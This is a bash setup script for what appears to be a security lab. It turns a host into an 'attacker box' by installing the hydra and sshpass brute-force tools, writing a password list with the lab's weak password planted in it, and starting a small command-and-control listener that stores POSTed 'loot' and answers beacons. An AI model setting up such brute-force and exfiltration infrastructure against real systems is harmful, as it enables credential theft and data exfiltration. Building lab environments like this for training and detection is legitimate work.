#!/usr/bin/env bash
# Runs ON lab-data: turns it into the attacker's machine inside the VPC.
# Installs hydra and sshpass, writes a password list, starts a listener on 8080
# that receives stolen data. Undo with teardown-data.sh.
set -euo pipefail
: "${WEAK_PASSWORD:?}"
export DEBIAN_FRONTEND=noninteractive
command -v hydra >/dev/null || apt-get install -y -qq hydra sshpass >/dev/null
install -d -m 700 /root/attacker
# Common passwords, with the real one buried part-way down (as in real lists).
python3 - "$WEAK_PASSWORD" > /root/attacker/passwords.txt <<'P'
import sys
base = ["123456","password","12345678","qwerty","123456789","12345","1234","111111","1234567","dragon",
        "123123","baseball","abc123","football","monkey","letmein","696969","shadow","master","666666",
        "qwertyuiop","123321","mustang","1234567890","michael","654321","superman","1qaz2wsx","7777777","121212",
        "Password1","Welcome1","Summer2025!","Spring2025!","Autumn2025!","Changeme1","Admin123","deploy","deploy123"]
print("\n".join(base[:37] + [sys.argv[1]] + base[37:]))
P
cat > /root/attacker/listener.py <<'P'
# Minimal "attacker server": saves anything POSTed and answers beacons.
import http.server, time
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0)); data = self.rfile.read(n)
        open(f"/root/attacker/loot-{int(time.time())}.bin", "wb").write(data)
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b"sleep")
http.server.HTTPServer(("0.0.0.0", 8080), H).serve_forever()
P
systemctl is-active --quiet lab-c2 || systemd-run --unit=lab-c2 --collect python3 /root/attacker/listener.py >/dev/null
sleep 1; ss -ltn | grep -q ':8080' && echo "attacker box ready: hydra, $(wc -l < /root/attacker/passwords.txt) passwords, listener on 8080"
